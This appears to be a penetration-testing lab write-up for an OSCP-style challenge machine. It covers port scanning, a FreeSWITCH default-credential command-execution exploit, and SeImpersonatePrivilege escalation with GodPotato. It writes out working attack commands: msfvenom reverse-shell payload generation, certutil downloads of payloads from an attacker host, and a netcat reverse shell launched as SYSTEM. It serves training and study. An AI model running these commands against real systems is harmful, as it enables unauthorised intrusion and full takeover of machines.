## Initial Foothold

Port scan `192.168.229.151`
```
PORT     STATE SERVICE          VERSION
80/tcp   open  http             Microsoft IIS httpd 10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows
2855/tcp open  msrp?
2856/tcp open  cesdinv?
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=FreeSWITCH/countryName=US
| Issuer: commonName=FreeSWITCH/countryName=US
| Public Key type: rsa
| Public Key bits: 4096
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2022-10-28T14:47:12
| Not valid after:  1986-09-04T08:18:56
| MD5:     e3d3 1a79 bff3 5962 afd7 8ceb ff13 3ab1
| SHA-1:   cab0 27d5 cfbf 62cf 882c 0ca7 7a6e e9f9 b908 2ae8
|_SHA-256: 31e9 a42e 5002 6098 ef51 d7c3 f1bf 14d0 d26e 553c fef1 d1f7 8dfb bd27 e5a7 ec3f
3389/tcp open  ms-wbt-server    Microsoft Terminal Services
| ssl-cert: Subject: commonName=OSCP
| Issuer: commonName=OSCP
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-05T14:42:36
| Not valid after:  2027-06-06T14:42:36
| MD5:     40be 77f9 7a1d a857 63c8 2096 1a56 202b
| SHA-1:   8272 076d 8c24 d9fd 410a 8355 3510 5bb0 dd79 f437
|_SHA-256: b2f4 5723 85a2 e673 1e3d eaf5 4e1b dbe0 18ee 6c64 f54f 1845 e162 e5f3 5119 abb3
| rdp-ntlm-info: 
|   Target_Name: OSCP
|   NetBIOS_Domain_Name: OSCP
|   NetBIOS_Computer_Name: OSCP
|   DNS_Domain_Name: OSCP
|   DNS_Computer_Name: OSCP
|   Product_Version: 10.0.19041
|_  System_Time: 2026-12-06T15:06:53+00:00
|_ssl-date: 2026-12-06T15:08:10+00:00; +6h59m59s from scanner time.
5060/tcp open  sip?
|_sip-methods: INVITE, ACK, BYE, CANCEL, OPTIONS, MESSAGE, INFO, UPDATE, REGISTER, REFER, NOTIFY, PUBLISH, SUBSCRIBE
5066/tcp open  stanag-5066?
| fingerprint-strings: 
|   GenericLines: 
|     HTTP/1.1 400 Bad Request
|_    Sec-WebSocket-Version: 13
5080/tcp open  onscreen?
5986/tcp open  wsmans?
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=Cloudbase-Init WinRM
| Issuer: commonName=Cloudbase-Init WinRM
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-05T14:44:38
| Not valid after:  2036-12-03T14:44:38
| MD5:     4e38 1722 6b6e fe7f b2b4 4876 35bf a0ef
| SHA-1:   36e8 2015 9a12 3db9 2ff3 11f4 02c0 5a4e 38c9 c340
|_SHA-256: e5b6 ffd8 1748 9cb5 1a3a 8692 c290 8c9b b892 165e 6bd4 312b 7882 92b5 8ff6 c878
|_ssl-date: 2026-12-06T15:08:10+00:00; +6h59m59s from scanner time.
7443/tcp open  oracleas-https?
| ssl-cert: Subject: commonName=FreeSWITCH/countryName=US
| Issuer: commonName=FreeSWITCH/countryName=US
| Public Key type: rsa
| Public Key bits: 4096
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2022-10-28T14:47:12
| Not valid after:  1986-09-04T08:18:56
| MD5:     e3d3 1a79 bff3 5962 afd7 8ceb ff13 3ab1
| SHA-1:   cab0 27d5 cfbf 62cf 882c 0ca7 7a6e e9f9 b908 2ae8
|_SHA-256: 31e9 a42e 5002 6098 ef51 d7c3 f1bf 14d0 d26e 553c fef1 d1f7 8dfb bd27 e5a7 ec3f
|_ssl-date: TLS randomness does not represent time
7680/tcp open  pando-pub?
8021/tcp open  freeswitch-event FreeSWITCH mod_event_socket
8081/tcp open  websocket?       (WebSocket version: 13)
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 400 Bad Request
|_    Sec-WebSocket-Version: 13
8082/tcp open  blackice-alerts?
| ssl-cert: Subject: commonName=FreeSWITCH/countryName=US
| Issuer: commonName=FreeSWITCH/countryName=US
| Public Key type: rsa
| Public Key bits: 4096
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2022-10-28T14:47:12
| Not valid after:  1986-09-04T08:18:56
| MD5:     e3d3 1a79 bff3 5962 afd7 8ceb ff13 3ab1
| SHA-1:   cab0 27d5 cfbf 62cf 882c 0ca7 7a6e e9f9 b908 2ae8
|_SHA-256: 31e9 a42e 5002 6098 ef51 d7c3 f1bf 14d0 d26e 553c fef1 d1f7 8dfb bd27 e5a7 ec3f
|_ssl-date: TLS randomness does not represent time
3 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :

```
Ports
- 80 (web) - default page for windows IIS. Feroxbuster and gobuster showed nothing.

Ran through all the ports on firefox and none turned up as a webpage. Decide to go search up freeswitch on exploitdb as it is mentioned multiple times on this nmap scan. Found
FreeSWITCH 1.10.1 - Default Credentials / Remote Command Execution
https://www.exploit-db.com/exploits/47799

Try running the exploit and it worked.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/Gust]
└─$ searchsploit -m  47799                                                           
  Exploit: FreeSWITCH 1.10.1 - Command Execution
      URL: https://www.exploit-db.com/exploits/47799
     Path: /usr/share/exploitdb/exploits/windows/remote/47799.txt
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/kali/offsec/challengelab/OSCPB/Gust/47799.txt

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/Gust]
└─$ python3 47799.py 192.168.229.151 whoami                    
Authenticated
Content-Type: api/response
Content-Length: 11

oscp\chris
```

Cook up a reverse shell payload.exe with msfvenom.
```
msfvenom -p windows/x64/shell_reverse_tcp -f exe -o payload.exe LHOST=192.168.45.161 LPORT=2855
certutil -urlcache -split -f http://192.168.45.161/payload.exe /Windows/Temp/payload.exe

```

## Privesc

```
C:\Users\chris\Desktop>whoami /all
whoami /all

USER INFORMATION
----------------

User Name  SID                                          
========== =============================================
oscp\chris S-1-5-21-861469990-2748031089-4170181761-1001


GROUP INFORMATION
-----------------

Group Name                           Type             SID          Attributes                                        
==================================== ================ ============ ==================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                 Well-known group S-1-5-6      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                        Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account           Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Label            S-1-16-12288                                                   


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeShutdownPrivilege           Shut down the system                      Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeUndockPrivilege             Remove computer from docking station      Disabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled
```

We can run GodPotato as there is SeImpersonatePrivilege.
```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP"

certutil -urlcache -f http://192.168.45.161/GodPotato-NET4.exe Godpotato.exe
certutil -urlcache -f http://192.168.45.161/nc.exe nc.exe

Godpotato.exe -cmd "cmd /c C:\Users\chris\Desktop\nc.exe 192.168.45.161 2856 -e cmd.exe"
```